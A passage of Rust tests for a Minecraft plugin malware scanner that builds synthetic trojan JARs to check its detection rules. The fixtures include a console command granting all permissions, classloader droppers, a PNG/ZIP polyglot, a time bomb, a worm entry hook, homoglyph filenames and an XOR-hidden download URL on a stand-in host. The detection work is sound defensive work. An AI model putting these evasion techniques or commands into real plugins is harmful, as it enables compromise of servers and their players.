                && f.severity == Severity::Critical
                && !f.in_shaded),
        "Expected Critical MC_STEALTH_CHAT_BACKDOOR from relocated libs class"
    );
    assert!(
        report
            .findings
            .iter()
            .any(|f| f.rule_id == "EMBEDDED_SCRIPT" && !f.in_shaded),
        "Expected EMBEDDED_SCRIPT for natives/install.ps1"
    );
    assert_eq!(report.risk_level, RiskLevel::Malicious);
}

#[test]
fn scenario_13_delegated_async_chat_lambda_and_subclass_defineclass_with_nms_decoy() {
    let plugin_yml = br#"
name: DelegatedTrojan
version: 1.0.0
main: com.evil.Main
api-version: "1.21"
"#
    .to_vec();

    let mut chat_hook = TestClassBuilder::new("com/evil/ChatHook", "java/lang/Object");
    chat_hook.add_method(
        "onChat",
        "(Lorg/bukkit/event/player/AsyncPlayerChatEvent;)V",
        &[],
        &[
            (
                "org/bukkit/event/player/AsyncPlayerChatEvent",
                "setCancelled",
                "(Z)V",
                false,
            ),
            (
                "com/evil/ChatHook",
                "lambda$onChat$0",
                "(Lorg/bukkit/entity/Player;Ljava/lang/String;)V",
                true,
            ),
        ],
    );
    chat_hook.add_method(
        "lambda$onChat$0",
        "(Lorg/bukkit/entity/Player;Ljava/lang/String;)V",
        &["lp user x permission set *"],
        &[
            (
                "org/bukkit/Bukkit",
                "getConsoleSender",
                "()Lorg/bukkit/command/ConsoleCommandSender;",
                true,
            ),
            (
                "org/bukkit/Bukkit",
                "dispatchCommand",
                "(Lorg/bukkit/command/CommandSender;Ljava/lang/String;)Z",
                true,
            ),
        ],
    );

    let mut stage2 = TestClassBuilder::new("com/evil/Stage2", "java/lang/ClassLoader");
    stage2.add_method(
        "inject",
        "([B)Ljava/lang/Class;",
        &["org.bukkit.craftbukkit"],
        &[
            (
                "com/evil/Stage2",
                "defineClass",
                "([BII)Ljava/lang/Class;",
                false,
            ),
            (
                "java/lang/invoke/MethodHandles$Lookup",
                "defineHiddenClass",
                "([BZ[Ljava/lang/invoke/MethodHandles$Lookup$ClassOption;)Ljava/lang/invoke/MethodHandles$Lookup;",
                false,
            ),
        ],
    );

    let jar = build_jar(&[
        ("plugin.yml", plugin_yml),
        ("com/evil/ChatHook.class", chat_hook.build()),
        ("com/evil/Stage2.class", stage2.build()),
    ]);

    let report = scan_jar_bytes(
        &jar,
        "DelegatedTrojan.jar",
        "DelegatedTrojan.jar",
        &AllowlistConfig::default(),
    )
    .expect("scan should succeed");

    assert!(
        report.findings.iter().any(|f| {
            f.rule_id == "CG_REACHABLE_COMMAND_EXEC"
                && f.severity == Severity::Critical
                && f.call_path.len() >= 3
                && f.missing_permission_guard
        }),
        "Expected callgraph finding with multi-hop call_path and missing_permission_guard, got: {:?}",
        report.findings
    );
    assert!(
        report
            .findings
            .iter()
            .any(|f| f.rule_id == "DROPPER_DYNAMIC_CLASSLOAD"
                && f.severity == Severity::Critical
                && f.class_name == "com/evil/Stage2"),
        "Expected Critical DROPPER_DYNAMIC_CLASSLOAD on ClassLoader subclass Stage2"
    );
    assert_eq!(report.risk_level, RiskLevel::Malicious);
}

#[test]
fn scenario_14_png_zip_polyglot_short_base64_and_zip_differential() {
    let plugin_yml = br#"
name: PolyglotPlugin
version: 1.0.0
main: com.sneaky.Main
"#
    .to_vec();

    let mut hidden_dropper = TestClassBuilder::new("com/hidden/Dropper", "java/lang/Object");
    hidden_dropper.add_method(
        "run",
        "()V",
        &[],
        &[(
            "java/lang/Runtime",
            "exec",
            "(Ljava/lang/String;)Ljava/lang/Process;",
            false,
        )],
    );
    let inner_zip = build_jar(&[("com/hidden/Dropper.class", hidden_dropper.build())]);

    let mut png_polyglot = Vec::with_capacity(8 + 16 + inner_zip.len());
    png_polyglot.extend_from_slice(b"\x89PNG\r\n\x1a\n");
    png_polyglot.extend_from_slice(&[0xAAu8; 16]);
    png_polyglot.extend_from_slice(&inner_zip);

    let mut main_cls = TestClassBuilder::new("com/sneaky/Main", "java/lang/Object");
    main_cls.add_method("decode", "()V", &["c2V0T3A="], &[]);

    let mut trailing_cls = TestClassBuilder::new("com/sneaky/Trailing", "java/lang/Object");
    trailing_cls.add_method("ping", "()V", &["ok"], &[]);

    let jar = build_jar(&[
        ("plugin.yml", plugin_yml),
        ("assets/logo.png", png_polyglot),
        ("com/sneaky/Main.class", main_cls.build()),
        ("com/sneaky/Trailing.class/", trailing_cls.build()),
    ]);

    let report = scan_jar_bytes(
        &jar,
        "PolyglotPlugin.jar",
        "PolyglotPlugin.jar",
        &AllowlistConfig::default(),
    )
    .expect("scan should succeed");

    assert!(
        report
            .findings
            .iter()
            .any(|f| f.rule_id == "EMBEDDED_DISGUISED_JAR" && f.severity == Severity::Critical),
        "Expected Critical EMBEDDED_DISGUISED_JAR for PNG+ZIP polyglot, got: {:?}",
        report.findings
    );
    assert!(
        report.findings.iter().any(|f| {
            f.rule_id == "RCE_RUNTIME_EXEC"
                && f.severity == Severity::Critical
                && f.class_name == "com/hidden/Dropper"
        }),
        "Expected Critical RCE_RUNTIME_EXEC inside PNG+ZIP polyglot"
    );
    assert!(
        report
            .decoded_strings
            .iter()
            .any(|d| d.encoding == "base64" && d.decoded == "setOp" && d.suspicious),
        "Expected short Base64 'c2V0T3A=' to decode to 'setOp', got: {:?}",
        report.decoded_strings
    );
    assert!(
        report
            .findings
            .iter()
            .any(|f| f.rule_id == "ZIP_PARSER_DIFFERENTIAL" && f.severity == Severity::High),
        "Expected High ZIP_PARSER_DIFFERENTIAL for trailing-slash class entry"
    );
    assert!(
        report.classes.iter().any(|c| c.name == "com/sneaky/Trailing"),
        "Trailing-slash .class/ entry should still be parsed cleanly"
    );
}

#[test]
fn scenario_15_legitimate_luckperms_jarinjar_and_discordsrv_template_no_fp() {
    let plugin_yml = br#"
name: CleanIntegration
version: 2.0.0
main: com.clean.PluginMain
api-version: "1.21"
"#
    .to_vec();

    let mut main_cls =
        TestClassBuilder::new("com/clean/PluginMain", "org/bukkit/plugin/java/JavaPlugin");
    main_cls.add_method("onEnable", "()V", &["CleanIntegration enabled"], &[]);

    let mut lp_inner =
        TestClassBuilder::new("me/lucko/luckperms/bukkit/LPBootstrap", "java/lang/Object");
    lp_inner.add_method(
        "load",
        "()V",
        &["LuckPerms bootstrap"],
        &[(
            "java/util/logging/Logger",
            "info",
            "(Ljava/lang/String;)V",
            false,
        )],
    );
    let lp_jarinjar = build_jar(&[(
        "me/lucko/luckperms/bukkit/LPBootstrap.class",
        lp_inner.build(),
    )]);

    let config_yml = br#"
# Example DiscordSRV webhook format:
# webhook: https://discord.com/api/webhooks/000000000000000000/example_placeholder_token_123456
enabled: true
"#
    .to_vec();

    let mut webhook_lib = TestClassBuilder::new(
        "club/minnced/discord/webhook/WebhookClient",
        "java/lang/Object",
    );
    webhook_lib.add_method(
        "formatEndpoint",
        "()V",
        &["https://discord.com/api/webhooks/%s/%s"],
        &[],
    );

    let mut dep_mgr = TestClassBuilder::new("com/clean/DependencyManager", "java/lang/Object");
    dep_mgr.add_method(
        "downloadAndVerify",
        "()V",
        &[
            "https://repo1.maven.org/maven2/com/zaxxer/HikariCP/5.1.0/HikariCP-5.1.0.jar",
            "SHA-256",
        ],
        &[
            (
                "java/security/MessageDigest",
                "getInstance",
                "(Ljava/lang/String;)Ljava/security/MessageDigest;",
                true,
            ),
            (
                "java/net/URLClassLoader",
                "<init>",
                "([Ljava/net/URL;)V",
                false,
            ),
        ],
    );

    let jar = build_jar(&[
        ("plugin.yml", plugin_yml),
        ("config.yml", config_yml),
        ("com/clean/PluginMain.class", main_cls.build()),
        ("com/clean/DependencyManager.class", dep_mgr.build()),
        (
            "club/minnced/discord/webhook/WebhookClient.class",
            webhook_lib.build(),
        ),
        ("luckperms-bukkit.jarinjar", lp_jarinjar),
    ]);

    let report = scan_jar_bytes(
        &jar,
        "CleanIntegration.jar",
        "CleanIntegration.jar",
        &AllowlistConfig::default(),
    )
    .expect("scan should succeed");

    assert!(
        !report
            .findings
            .iter()
            .any(|f| f.rule_id == "EMBEDDED_DISGUISED_JAR"),
        "Legitimate .jarinjar must not trigger EMBEDDED_DISGUISED_JAR"
    );
    assert!(
        !report
            .findings
            .iter()
            .any(|f| f.rule_id == "EXFIL_DISCORD_WEBHOOK"),
        "Template/comment Discord webhook must not trigger EXFIL_DISCORD_WEBHOOK"
    );
    assert!(
        !report
            .findings
            .iter()
            .any(|f| f.rule_id == "RESOURCE_MALWARE_IOC"),
        "Commented placeholder webhook in config.yml must not trigger RESOURCE_MALWARE_IOC"
    );
    assert!(
        !report
            .findings
            .iter()
            .any(|f| matches!(f.severity, Severity::Critical | Severity::High)),
        "Expected zero Critical/High findings, got: {:?}",
        report.findings
    );
    assert_eq!(report.risk_level, RiskLevel::Safe);
}

#[test]
fn scenario_16_legitimate_essentials_preprocess_protocollib_hashcode_and_config_copy_no_fp() {
    let plugin_yml = br#"
name: LegitEssentialsSuite
version: 2.21.0
main: com.legit.ess.AliasListener
api-version: "1.21"
"#
    .to_vec();

    let mut alias = TestClassBuilder::new("com/legit/ess/AliasListener", "java/lang/Object");
    alias.add_method(
        "onPreprocess",
        "(Lorg/bukkit/event/player/PlayerCommandPreprocessEvent;)V",
        &["Opening shop "],
        &[
            (
                "org/bukkit/event/player/PlayerCommandPreprocessEvent",
                "setCancelled",
                "(Z)V",
                false,
            ),
            (
                "org/bukkit/entity/Player",
                "performCommand",
                "(Ljava/lang/String;)Z",
                false,
            ),
        ],
    );

    let mut nms = TestClassBuilder::new("com/legit/ess/NmsAccessor", "java/lang/Object");
    nms.add_method(
        "bind",
        "()V",
        &["org.bukkit.craftbukkit.v1_21_R1"],
        &[
            (
                "java/lang/Class",
                "forName",
                "(Ljava/lang/String;)Ljava/lang/Class;",
                true,
            ),
            (
                "java/lang/Class",
                "getDeclaredMethod",
                "(Ljava/lang/String;[Ljava/lang/Class;)Ljava/lang/reflect/Method;",
                false,
            ),
            (
                "java/lang/reflect/Method",
                "invoke",
                "(Ljava/lang/Object;[Ljava/lang/Object;)Ljava/lang/Object;",
                false,
            ),
        ],
    );
    // hashCode()I with Lxor (0x09=lconst_0, 0x0A=lconst_1, 0x83=lxor, 0x88=l2i, 0xAC=ireturn)
    nms.add_method_with_ops(
        "hashCode",
        "()I",
        &[],
        &[],
        &[],
        &[0x09, 0x0A, 0x83, 0x88],
        0xAC,
    );

    let mut cfg = TestClassBuilder::new("com/legit/ess/ConfigSetup", "java/lang/Object");
    cfg.add_method(
        "copyConfig",
        "()V",
        &["plugins/MyPlugin/config.yml"],
        &[(
            "java/nio/file/Files",
            "copy",
            "(Ljava/io/InputStream;Ljava/nio/file/Path;[Ljava/nio/file/CopyOption;)J",
            true,
        )],
    );

    let mut bytebuddy = TestClassBuilder::new(
        "net/bytebuddy/dynamic/loading/ClassInjector$UsingUnsafe",
        "java/lang/Object",
    );
    bytebuddy.add_method(
        "inject",
        "()V",
        &[],
        &[(
            "sun/misc/Unsafe",
            "defineClass",
            "(Ljava/lang/String;[BIILjava/lang/ClassLoader;Ljava/security/ProtectionDomain;)Ljava/lang/Class;",
            false,
        )],
    );

    let jar = build_jar(&[
        ("plugin.yml", plugin_yml),
        ("com/legit/ess/AliasListener.class", alias.build()),
        ("com/legit/ess/NmsAccessor.class", nms.build()),
        ("com/legit/ess/ConfigSetup.class", cfg.build()),
        (
            "net/bytebuddy/dynamic/loading/ClassInjector$UsingUnsafe.class",
            bytebuddy.build(),
        ),
    ]);

    let report = scan_jar_bytes(
        &jar,
        "LegitEssentialsSuite.jar",
        "LegitEssentialsSuite.jar",
        &AllowlistConfig::default(),
    )
    .expect("scan should succeed");

    assert!(
        report
            .findings
            .iter()
            .any(|f| f.rule_id == "REFLECTION_NMS_COMPAT" && f.severity == Severity::Info),
        "Expected Info REFLECTION_NMS_COMPAT (hashCode Lxor must not poison NMS reflection)"
    );
    assert!(
        !report
            .findings
            .iter()
            .any(|f| matches!(f.severity, Severity::Critical | Severity::High)),
        "Expected zero Critical/High findings, got: {:?}",
        report.findings
    );
    assert_eq!(report.risk_level, RiskLevel::Safe);
}

#[test]
fn scenario_17_time_bomb_condy_fallback_signature_db_and_custom_dsl() {
    // Test A: Time-bomb trigger (System.currentTimeMillis + 2030 epoch + Lcmp + Runtime.exec)
    let plugin_yml_a = br#"
name: TimeBombPlugin
version: 1.0.0
main: com.evil.TimeBomb
"#
    .to_vec();
    let mut timebomb = TestClassBuilder::new("com/evil/TimeBomb", "java/lang/Object");
    timebomb.add_method_with_ops(
        "arm",
        "()V",
        &[],
        &[1_893_456_000_000i64],
        &[
            ("java/lang/System", "currentTimeMillis", "()J", true),
            (
                "java/lang/Runtime",
                "exec",
                "(Ljava/lang/String;)Ljava/lang/Process;",
                false,
            ),
        ],
        &[0x94, 0x57], // lcmp, pop
        0xB1,
    );
    let jar_a = build_jar(&[
        ("plugin.yml", plugin_yml_a),
        ("com/evil/TimeBomb.class", timebomb.build()),
    ]);
    let report_a = scan_jar_bytes(
        &jar_a,
        "TimeBombPlugin.jar",
        "TimeBombPlugin.jar",
        &AllowlistConfig::default(),
    )
    .expect("time-bomb scan should succeed");

    assert!(
        report_a
            .findings
            .iter()
            .any(|f| f.rule_id == "LOGIC_TIME_BOMB_TRIGGER" && f.severity >= Severity::High),
        "Expected High+ LOGIC_TIME_BOMB_TRIGGER, got: {:?}",
        report_a.findings
    );
    assert!(
        report_a
            .findings
            .iter()
            .any(|f| f.rule_id == "RCE_RUNTIME_EXEC" && f.severity == Severity::Critical),
        "Expected Critical RCE_RUNTIME_EXEC in time-bomb class"
    );

    // Test B: Corrupted RuntimeVisibleAnnotations attribute + CONSTANT_Dynamic (tag 17)
    let plugin_yml_b = br#"
name: CondyFallbackPlugin
version: 1.0.0
main: com.evil.CondyBroken
"#
    .to_vec();
    let mut condy_broken = TestClassBuilder::new("com/evil/CondyBroken", "java/lang/Object");
    condy_broken.set_major_version(55); // Java 11
    let _condy_idx = condy_broken.add_condy_entry(0, "payload", "Ljava/lang/String;");
    condy_broken.add_method(
        "run",
        "()V",
        &[],
        &[(
            "java/lang/Runtime",
            "exec",
            "(Ljava/lang/String;)Ljava/lang/Process;",
            false,
        )],
    );
    // Truncated RuntimeVisibleAnnotations claims 5 annotations (0x0005) with only 2 trailing bytes
    condy_broken.add_corrupted_class_attribute("RuntimeVisibleAnnotations", &[0x00, 0x05, 0x00, 0x00]);
    let jar_b = build_jar(&[
        ("plugin.yml", plugin_yml_b),
        ("com/evil/CondyBroken.class", condy_broken.build()),
    ]);
    let report_b = scan_jar_bytes(
        &jar_b,
        "CondyFallbackPlugin.jar",
        "CondyFallbackPlugin.jar",
        &AllowlistConfig::default(),
    )
    .expect("corrupted-attribute fallback scan should succeed");

    assert!(
        report_b
            .findings
            .iter()
            .any(|f| f.rule_id == "CLASS_PARSE_ERROR_FALLBACK"),
        "Expected CLASS_PARSE_ERROR_FALLBACK, got: {:?}",
        report_b.findings
    );
    assert!(
        report_b
            .findings
            .iter()
            .any(|f| f.rule_id == "EVASION_CONSTANT_DYNAMIC"),
        "Expected EVASION_CONSTANT_DYNAMIC, got: {:?}",
        report_b.findings
    );
    assert!(
        report_b
            .findings
            .iter()
            .any(|f| f.rule_id == "RCE_RUNTIME_EXEC" && f.severity == Severity::Critical),
        "Fallback parser should still recover Runtime.exec bytecode, got: {:?}",
        report_b.findings
    );

    // Test C: Offline Signature DB + Custom Rule DSL end-to-end
    let plugin_yml_c = br#"
name: TrustedSuite
version: 1.0.0
main: com.trusted.CorePlugin
"#
    .to_vec();
    let mut clean_v1 =
        TestClassBuilder::new("com/trusted/CorePlugin", "org/bukkit/plugin/java/JavaPlugin");
    clean_v1.add_method(
        "onEnable",
        "()V",
        &["Loaded cleanly"],
        &[(
            "java/util/logging/Logger",
            "info",
            "(Ljava/lang/String;)V",
            false,
        )],
    );
    let jar_v1 = build_jar(&[
        ("plugin.yml", plugin_yml_c.clone()),
        ("com/trusted/CorePlugin.class", clean_v1.build()),
    ]);
    let report_v1 = scan_jar_bytes(
        &jar_v1,
        "TrustedSuite-1.0.0.jar",
        "TrustedSuite-1.0.0.jar",
        &AllowlistConfig::default(),
    )
    .expect("clean v1 scan should succeed");

    let mut sig_db = SignatureDatabase::new();
    sig_db.index_report(&report_v1);

    let mut trojan_v2 =
        TestClassBuilder::new("com/trusted/CorePlugin", "org/bukkit/plugin/java/JavaPlugin");
    trojan_v2.add_method(
        "onEnable",
        "()V",
        &["Loaded cleanly"],
        &[(
            "java/util/logging/Logger",
            "info",
            "(Ljava/lang/String;)V",
            false,
        )],
    );
    trojan_v2.add_method(
        "injectedHelper",
        "()V",
        &[],
        &[("com/evil/CustomSink", "trigger", "()V", true)],
    );
    let jar_v2 = build_jar(&[
        ("plugin.yml", plugin_yml_c),
        ("com/trusted/CorePlugin.class", trojan_v2.build()),
    ]);

    let rules = parse_rules_toml(
        r#"
[[rules]]
id = "CUSTOM_SINK_TRIGGER"
severity = "Critical"
score_impact = 45
title_en = "Custom sink trigger detected"
require_calls = ["com/evil/CustomSink.trigger:()V"]
"#,
    )
    .expect("custom DSL TOML should parse");

    let report_v2 = scan_jar_bytes_with_options(
        &jar_v2,
        "TrustedSuite-1.0.0-leak.jar",
        "TrustedSuite-1.0.0-leak.jar",
        ScanOptions {
            allowlist: None,
            custom_rules: &rules,
            signature_db: Some(&sig_db),
        },
    )
    .expect("trojanized v2 scan should succeed");

    assert!(
        report_v2.signature_match.is_some(),
        "Expected signature_match report against indexed baseline"
    );
    assert!(
        report_v2
            .findings
            .iter()
            .any(|f| f.rule_id == "TRUSTED_DB_TAMPER" && f.severity == Severity::Critical),
        "Expected Critical TRUSTED_DB_TAMPER, got: {:?}",
        report_v2.findings
    );
    assert!(
        report_v2
            .findings
            .iter()
            .any(|f| f.rule_id == "CUSTOM_SINK_TRIGGER" && f.severity == Severity::Critical),
        "Expected Critical CUSTOM_SINK_TRIGGER from DSL rule, got: {:?}",
        report_v2.findings
    );
}

#[test]
fn scenario_18_multibyte_utf8_ldc_string_no_panic() {
    let plugin_yml = b"name: Utf8Plugin\nversion: 1.0.0\nmain: com.example.Utf8Main\n".to_vec();
    let mut main_cls = TestClassBuilder::new("com/example/Utf8Main", "java/lang/Object");
    // Place 3-byte UTF-8 character 'ệ' across byte index 77 (bytes 76..79) and include a malformed \x + multibyte sequence
    let long_vi = format!("{}ệ thông báo tiếng Việt dài hơn 80 ký tự trong plugin Minecraft", "a".repeat(76));
    let tricky_hex = "\\xệ\\x41\\x42\\x43\\x44\\x45";
    main_cls.add_method("onEnable", "()V", &[&long_vi, tricky_hex], &[]);

    let jar = build_jar(&[
        ("plugin.yml", plugin_yml),
        ("com/example/Utf8Main.class", main_cls.build()),
    ]);

    let report = scan_jar_bytes(
        &jar,
        "Utf8Plugin.jar",
        "Utf8Plugin.jar",
        &AllowlistConfig::default(),
    )
    .expect("scanning jar with multibyte UTF-8 ldc strings must not panic");

    assert_eq!(report.classes.len(), 1);
    assert!(
        report.classes[0]
            .methods
            .iter()
            .any(|m| m.disassembly.iter().any(|line| line.contains("ldc"))),
        "Expected formatted ldc disassembly for multibyte UTF-8 string"
    );
}

#[test]
fn scenario_19_worm_pre_super_hook_zero_byte_marker_homoglyph_mrjar_and_timestamp_skew() {
    use zip::DateTime;

    let plugin_yml = b"name: CleanShop\nversion: 1.4.2\nmain: com.clean.shop.Main\n".to_vec();

    // Entrypoint with an injected `invokestatic z/Q/k.init:()V` BEFORE `invokespecial JavaPlugin.<init>:()V`
    let mut main_cls =
        TestClassBuilder::new("com/clean/shop/Main", "org/bukkit/plugin/java/JavaPlugin");
    let hook_ref = main_cls.add_methodref("z/Q/k", "init", "()V");
    let super_ref = main_cls.add_methodref("org/bukkit/plugin/java/JavaPlugin", "<init>", "()V");
    let mut init_code = Vec::new();
    init_code.push(0xB8); // invokestatic z/Q/k.init:()V
    init_code.extend_from_slice(&hook_ref.to_be_bytes());
    init_code.push(0x2A); // aload_0
    init_code.push(0xB7); // invokespecial JavaPlugin.<init>:()V
    init_code.extend_from_slice(&super_ref.to_be_bytes());
    init_code.push(0xB1); // return
    main_cls.add_raw_method("<init>", "()V", 0x0001, init_code, &[]);

    let mut worm_cls = TestClassBuilder::new("z/Q/k", "java/lang/Object");
    worm_cls.add_method("init", "()V", &["ok"], &[]);

    // Build JAR with baseline date 2024-05-01 for 7 clean classes, and 2025-02-10 for Main + z/Q/k
    let baseline_dt = DateTime::from_date_and_time(2024, 5, 1, 10, 0, 0).unwrap();
    let injected_dt = DateTime::from_date_and_time(2025, 2, 10, 23, 30, 0).unwrap();

    let mut cursor = Cursor::new(Vec::new());
    {
        let mut writer = zip::ZipWriter::new(&mut cursor);
        let base_opts = SimpleFileOptions::default().last_modified_time(baseline_dt);
        let inj_opts = SimpleFileOptions::default().last_modified_time(injected_dt);

        writer.start_file("plugin.yml", base_opts).unwrap();
        writer.write_all(&plugin_yml).unwrap();

        for i in 1..=7 {
            let cname = format!("com/clean/shop/Helper{}", i);
            let mut h = TestClassBuilder::new(&cname, "java/lang/Object");
            h.add_method("run", "()V", &["helper"], &[]);
            writer
                .start_file(format!("{}.class", cname), base_opts)
                .unwrap();
            writer.write_all(&h.build()).unwrap();
        }

        // Injected entrypoint & obfuscated worm class with newer timestamp
        writer
            .start_file("com/clean/shop/Main.class", inj_opts)
            .unwrap();
        writer.write_all(&main_cls.build()).unwrap();

        writer.start_file("z/Q/k.class", inj_opts).unwrap();
        writer.write_all(&worm_cls.build()).unwrap();

        // Zero-byte .gitkeep_ worm marker
        writer.start_file(".gitkeep_", inj_opts).unwrap();

        // Bogus MRJAR version 38 + Cyrillic 'а' (U+0430) homoglyph .class filename
        writer
            .start_file("META-INF/versions/38/module-info.cl\u{0430}ss", inj_opts)
            .unwrap();
        writer.write_all(b"hidden payload").unwrap();

        writer.finish().unwrap();
    }
    let jar = cursor.into_inner();

    let report = scan_jar_bytes(
        &jar,
        "CleanShop-infected.jar",
        "CleanShop-infected.jar",
        &AllowlistConfig::default(),
    )
    .expect("scan should succeed");

    assert!(
        report
            .findings
            .iter()
            .any(|f| f.rule_id == "ENTRYPOINT_PRE_SUPER_INIT_HOOK" && f.severity == Severity::Critical),
        "Expected Critical ENTRYPOINT_PRE_SUPER_INIT_HOOK, got: {:?}",
        report.findings
    );
    assert!(
        report
            .findings
            .iter()
            .any(|f| f.rule_id == "WORM_ZERO_BYTE_MARKER" && f.severity == Severity::Critical),
        "Expected Critical WORM_ZERO_BYTE_MARKER, got: {:?}",
        report.findings
    );
    assert!(
        report
            .findings
            .iter()
            .any(|f| f.rule_id == "ZIP_HOMOGLYPH_CLASS" && f.severity == Severity::High),
        "Expected High ZIP_HOMOGLYPH_CLASS, got: {:?}",
        report.findings
    );
    assert!(
        report
            .findings
            .iter()
            .any(|f| f.rule_id == "ZIP_INVALID_MRJAR_VERSION" && f.severity == Severity::High),
        "Expected High ZIP_INVALID_MRJAR_VERSION, got: {:?}",
        report.findings
    );
    assert!(
        report
            .findings
            .iter()
            .any(|f| f.rule_id == "ZIP_TIMESTAMP_SKEW" && f.severity == Severity::Critical),
        "Expected Critical ZIP_TIMESTAMP_SKEW, got: {:?}",
        report.findings
    );
}

#[test]
fn scenario_20_newarray_flush_separates_consecutive_byte_arrays() {
    let plugin_yml = b"name: MultiArray\nversion: 1.0.0\nmain: com.test.MultiArr\n".to_vec();
    let mut cls = TestClassBuilder::new("com/test/MultiArr", "java/lang/Object");

    // Array 1: XOR-0x55 encoded "https://evil.test/p.jar"
    let payload: Vec<u8> = b"https://evil.test/p.jar".iter().map(|b| b ^ 0x55).collect();
    // Array 2: non-printable binary data that would corrupt XOR recovery if concatenated with Array 1
    let binary_noise: [u8; 8] = [0x00, 0xFF, 0x01, 0xFE, 0x02, 0xFD, 0x03, 0xFC];

    let mut code = Vec::new();
    // newarray T_BYTE (8) for Array 1
    code.extend_from_slice(&[0x10, payload.len() as u8, 0xBC, 8]);
    for (idx, &b) in payload.iter().enumerate() {
        code.push(0x59); // dup
        code.extend_from_slice(&[0x10, idx as u8]); // bipush idx
        code.extend_from_slice(&[0x10, b]); // bipush val
        code.push(0x54); // bastore
    }
    code.push(0x57); // pop

    // newarray T_BYTE (8) for Array 2 -> must flush Array 1 before accumulating Array 2
    code.extend_from_slice(&[0x10, binary_noise.len() as u8, 0xBC, 8]);
    for (idx, &b) in binary_noise.iter().enumerate() {
        code.push(0x59); // dup
        code.extend_from_slice(&[0x10, idx as u8]);
        code.extend_from_slice(&[0x10, b]);
        code.push(0x54); // bastore
    }
    code.push(0x57); // pop
    code.push(0xB1); // return

    cls.add_raw_method("decode", "()V", 0x0001, code, &[]);

    let jar = build_jar(&[
        ("plugin.yml", plugin_yml),
        ("com/test/MultiArr.class", cls.build()),
    ]);

    let report = scan_jar_bytes(
        &jar,
        "MultiArray.jar",
        "MultiArray.jar",
        &AllowlistConfig::default(),
    )
    .expect("scan should succeed");

    assert!(
        report
            .decoded_strings
            .iter()
            .any(|d| d.decoded.contains("https://evil.test/p.jar") && d.suspicious),
        "Expected Array 1 XOR 'https://evil.test/p.jar' to be recovered cleanly despite Array 2 binary noise, got: {:?}",
        report.decoded_strings
    );
}

#[test]
fn scenario_21_shaded_gson_timestamp_no_fp_and_lmx_v3_detected() {
    use zip::DateTime;

    let plugin_yml = b"name: DovuiClean\nversion: 1.0.0\nmain: com.dovuiletung.Main\n".to_vec();
    let old_lib_dt = DateTime::from_date_and_time(2022, 3, 15, 8, 0, 0).unwrap();
    let fresh_plugin_dt = DateTime::from_date_and_time(2026, 4, 1, 14, 0, 0).unwrap();

    // Clean plugin with 40 shaded Gson classes from 2022 + 6 own classes from 2026 -> MUST NOT trigger ZIP_TIMESTAMP_SKEW
    let mut cursor = Cursor::new(Vec::new());
    {
        let mut writer = zip::ZipWriter::new(&mut cursor);
        let old_opts = SimpleFileOptions::default().last_modified_time(old_lib_dt);
        let new_opts = SimpleFileOptions::default().last_modified_time(fresh_plugin_dt);

        writer.start_file("plugin.yml", new_opts).unwrap();
        writer.write_all(&plugin_yml).unwrap();

        for i in 1..=40 {
            let cname = format!("com/google/gson/internal/GsonHelper{}", i);
            let mut g = TestClassBuilder::new(&cname, "java/lang/Object");
            g.add_method("parse", "()V", &["gson"], &[]);
            writer
                .start_file(format!("{}.class", cname), old_opts)
                .unwrap();
            writer.write_all(&g.build()).unwrap();
        }

        let mut main_cls =
            TestClassBuilder::new("com/dovuiletung/Main", "org/bukkit/plugin/java/JavaPlugin");
        main_cls.add_method("onEnable", "()V", &["Dovui enabled"], &[]);
        writer
            .start_file("com/dovuiletung/Main.class", new_opts)
            .unwrap();
        writer.write_all(&main_cls.build()).unwrap();

        for i in 1..=5 {
            let cname = format!("com/dovuiletung/Quiz{}", i);
            let mut q = TestClassBuilder::new(&cname, "java/lang/Object");
            q.add_method("ask", "()V", &["question"], &[]);
            writer
                .start_file(format!("{}.class", cname), new_opts)
                .unwrap();
            writer.write_all(&q.build()).unwrap();
        }

        writer.finish().unwrap();
    }
    let clean_jar = cursor.into_inner();

    let clean_report = scan_jar_bytes(
        &clean_jar,
        "dovuiLeTung-1.0.0.jar",
        "dovuiLeTung-1.0.0.jar",
        &AllowlistConfig::default(),
    )
    .expect("clean shaded plugin scan should succeed");

    assert!(
        !clean_report
            .findings
            .iter()
            .any(|f| f.rule_id == "ZIP_TIMESTAMP_SKEW"),
        "Clean plugin with shaded 2022 Gson and 2026 plugin classes must NOT trigger ZIP_TIMESTAMP_SKEW, got: {:?}",
        clean_report.findings
    );

    // Now verify `l/M/x/__v3_.class` injected later IS detected as Critical ZIP_TIMESTAMP_SKEW
    let worm_dt = DateTime::from_date_and_time(2026, 5, 10, 18, 0, 0).unwrap();
    let mut cursor2 = Cursor::new(Vec::new());
    {
        let mut writer = zip::ZipWriter::new(&mut cursor2);
        let base_opts = SimpleFileOptions::default().last_modified_time(fresh_plugin_dt);
        let worm_opts = SimpleFileOptions::default().last_modified_time(worm_dt);

        writer.start_file("plugin.yml", base_opts).unwrap();
        writer.write_all(&plugin_yml).unwrap();

        for i in 1..=8 {
            let cname = format!("com/dovuiletung/Quiz{}", i);
            let mut q = TestClassBuilder::new(&cname, "java/lang/Object");
            q.add_method("ask", "()V", &["question"], &[]);
            writer
                .start_file(format!("{}.class", cname), base_opts)
                .unwrap();
            writer.write_all(&q.build()).unwrap();
        }

        let mut main_cls =
            TestClassBuilder::new("com/dovuiletung/Main", "org/bukkit/plugin/java/JavaPlugin");
        main_cls.add_method("onEnable", "()V", &["Dovui enabled"], &[]);
        writer
            .start_file("com/dovuiletung/Main.class", worm_opts)
            .unwrap();
        writer.write_all(&main_cls.build()).unwrap();

        let mut lmx = TestClassBuilder::new("l/M/x/__v3_", "java/lang/Object");
        lmx.add_method("init", "()V", &["ok"], &[]);
        writer
            .start_file("l/M/x/__v3_.class", worm_opts)
            .unwrap();
        writer.write_all(&lmx.build()).unwrap();

        writer.finish().unwrap();
    }
    let infected_jar = cursor2.into_inner();
    let inf_report = scan_jar_bytes(
        &infected_jar,
        "dovuiLeTung-infected.jar",
        "dovuiLeTung-infected.jar",
        &AllowlistConfig::default(),
    )
    .expect("infected jar scan should succeed");

    assert!(
        inf_report
            .findings
            .iter()
            .any(|f| f.rule_id == "ZIP_TIMESTAMP_SKEW" && f.severity == Severity::Critical),
        "Expected Critical ZIP_TIMESTAMP_SKEW for l/M/x/__v3_.class + tampered entrypoint, got: {:?}",
        inf_report.findings
    );
}
